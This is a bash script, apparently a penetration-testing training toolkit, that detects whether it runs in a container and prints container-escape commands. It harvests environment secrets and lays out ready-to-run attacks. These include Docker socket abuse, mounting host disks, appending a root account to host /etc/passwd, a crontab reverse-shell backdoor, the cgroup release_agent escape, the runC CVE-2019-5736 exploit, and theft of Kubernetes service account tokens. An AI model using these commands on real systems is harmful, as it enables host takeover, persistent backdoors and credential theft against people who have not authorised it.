#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Docker & Container Escape Reference
#
# Usage:
#   ./docker_escape.sh [check|all]
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

MODE="${1:-check}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║       DOCKER & CONTAINER ESCAPE REFERENCE               ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"

# ─────────────────────────────────────────────
# Check if we are inside a container
# ─────────────────────────────────────────────
check_container() {
    label "CONTAINER DETECTION"
    local IN_DOCKER=false
    local IN_LXC=false
    local PRIVILEGED=false
    local DOCKER_SOCK=false

    # Docker check
    [[ -f /.dockerenv ]] && { hit "Inside Docker container (/.dockerenv found)"; IN_DOCKER=true; }
    grep -q docker /proc/1/cgroup 2>/dev/null && { hit "cgroup shows docker"; IN_DOCKER=true; }
    grep -q kubepods /proc/1/cgroup 2>/dev/null && { hit "Inside Kubernetes pod"; IN_DOCKER=true; }

    # LXC check
    grep -q lxc /proc/1/cgroup 2>/dev/null && { hit "Inside LXC container"; IN_LXC=true; }

    # Privileged container (most dangerous)
    if [[ -e /dev/sda || -e /dev/sda1 ]] && [[ "$IN_DOCKER" == true ]]; then
        hit "PRIVILEGED CONTAINER DETECTED! (host /dev accessible)"
        PRIVILEGED=true
    fi
    # Check capabilities
    CAP=$(cat /proc/1/status 2>/dev/null | grep CapEff)
    info "Capabilities: $CAP"
    echo "$CAP" | grep -q "0000003fffffffff\|ffffffffffffffff" && hit "FULL CAPABILITIES = PRIVILEGED CONTAINER!"

    # Docker socket
    [[ -w /var/run/docker.sock ]] && { hit "Docker socket writable: /var/run/docker.sock"; DOCKER_SOCK=true; }

    # User in docker group
    id | grep -q docker && hit "Current user is in docker group!"

    # Mount namespace check
    cat /proc/mounts 2>/dev/null | grep -q "overlay\|aufs" && ok "Overlay filesystem detected (container filesystem)"

    # Useful env vars leaking
    env 2>/dev/null | grep -iE 'TOKEN|SECRET|PASSWORD|KEY|API' | head -n 10

    echo
    info "Summary:"
    [[ "$IN_DOCKER" == true ]] && echo "  → In Docker: YES" || echo "  → In Docker: NO (or check failed)"
    [[ "$PRIVILEGED" == true ]] && echo "  → Privileged: YES — host escape likely!" || echo "  → Privileged: not detected"
    [[ "$DOCKER_SOCK" == true ]] && echo "  → Docker socket: WRITABLE — escape via socket!" || echo "  → Docker socket: not accessible"

    echo
    [[ "$IN_DOCKER" != true ]] && { warn "Does not appear to be inside a container. Exiting check."; return; }
}

# ─────────────────────────────────────────────
# Escape Techniques Reference
# ─────────────────────────────────────────────
escape_techniques() {
    label "1. DOCKER SOCKET ABUSE (Most Common)"
    echo "  # If /var/run/docker.sock is mounted inside the container:"
    echo "  ls -la /var/run/docker.sock"
    echo
    echo "  # Escape via docker CLI:"
    echo "  docker run -v /:/mnt --rm -it alpine chroot /mnt sh"
    echo
    echo "  # Escape via curl + API:"
    echo '  curl -s --unix-socket /var/run/docker.sock -X POST \'
    echo '    -H "Content-Type: application/json" \'
    echo '    -d '"'"'{"Image":"alpine","Cmd":["/bin/sh"],"Mounts":[{"Type":"bind","Source":"/","Target":"/mnt","RW":true}],"HostConfig":{"Binds":["/:/mnt"]}}'"'"' \'
    echo '    http://localhost/containers/create'
    echo
    echo "  # Metasploit:"
    echo "  use exploit/linux/local/docker_daemon_privilege_escalation"

    label "2. PRIVILEGED CONTAINER → HOST ROOT"
    echo "  # Check if privileged:"
    echo "  ls /dev/sd*  # host block devices visible = privileged"
    echo "  cat /proc/1/status | grep CapEff  # all 1s = privileged"
    echo
    echo "  # Mount host filesystem:"
    echo "  fdisk -l  # find host partition (e.g. /dev/sda1)"
    echo "  mkdir /tmp/hostfs && mount /dev/sda1 /tmp/hostfs"
    echo "  ls /tmp/hostfs  # host root filesystem!"
    echo "  chroot /tmp/hostfs bash"
    echo
    echo "  # Add root user to host /etc/passwd:"
    echo "  echo 'escape:\$1\$XYZ\$hash:0:0:root:/root:/bin/bash' >> /tmp/hostfs/etc/passwd"
    echo "  # SSH to host as escape user"
    echo
    echo "  # Inject crontab backdoor to host:"
    echo '  echo "* * * * * root bash -i >& /dev/tcp/LHOST/LPORT 0>&1" >> /tmp/hostfs/etc/crontab'

    label "3. CGROUP RELEASE AGENT ESCAPE (CVE-2022-0492)"
    echo "  # Classic container escape via cgroup v1:"
    cat << 'CGEOF'
  mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
  echo 1 > /tmp/cgrp/x/notify_on_release
  host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
  echo "$host_path/cmd" > /tmp/cgrp/release_agent
  echo '#!/bin/sh' > /cmd
  echo "bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'" >> /cmd
  chmod a+x /cmd
  sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
CGEOF

    label "4. KERNEL EXPLOIT (runC CVE-2019-5736)"
    echo "  # Overwrites runc binary on host when container starts:"
    echo "  git clone https://github.com/Frichetten/CVE-2019-5736-PoC"
    echo "  go build main.go && ./main"
    echo "  # Attacker on host must run a new container to trigger"

    label "5. NAMESPACE ESCAPE (SYS_ADMIN capability)"
    echo "  # If SYS_ADMIN capability is set:"
    echo "  cat /proc/1/status | grep CapEff"
    echo "  # Mount host filesystem via nsenter:"
    echo "  nsenter --target 1 --mount --uts --ipc --net --pid -- bash"
    echo "  # Or:"
    echo "  nsenter -t 1 -m -u -i -n -p bash"

    label "6. K8S / KUBERNETES ESCAPE"
    echo "  # Check for mounted service account token:"
    echo "  ls /var/run/secrets/kubernetes.io/serviceaccount/"
    echo "  cat /var/run/secrets/kubernetes.io/serviceaccount/token"
    echo
    echo "  # Use token to query K8s API:"
    echo "  TOKEN=\$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)"
    echo "  curl -k -H \"Authorization: Bearer \$TOKEN\" https://kubernetes.default.svc/api/v1/namespaces"
    echo
    echo "  # Create privileged pod to escape:"
    cat << 'K8SEOF'
  kubectl apply -f - <<EOF
  apiVersion: v1
  kind: Pod
  metadata:
    name: escape
  spec:
    containers:
    - name: escape
      image: ubuntu
      command: ["/bin/bash", "-c", "chroot /mnt/host bash"]
      volumeMounts:
      - mountPath: /mnt/host
        name: host
    volumes:
    - name: host
      hostPath:
        path: /
  EOF
K8SEOF

    label "7. QUICK AUTOMATED ESCAPE TOOLS"
    echo "  # CDK (Container Danger Kit):"
    echo "  ./cdk evaluate  # auto-detect escape vectors"
    echo "  ./cdk run docker-sock-container-escape"
    echo "  # Download: https://github.com/cdk-team/CDK/releases"
    echo
    echo "  # deepce:"
    echo "  ./deepce.sh  # container escape + privilege escalation checker"
    echo "  # Download: wget https://github.com/stealthcopter/deepce/raw/main/deepce.sh"
}

# ─────────────────────────────────────────────
# Dispatch
# ─────────────────────────────────────────────
case "${MODE,,}" in
    check)
        check_container
        info "Run '$0 all' to see all escape techniques."
        ;;
    all)
        check_container
        escape_techniques
        ;;
    *)
        echo "Usage: $0 [check|all]"
        exit 1
        ;;
esac
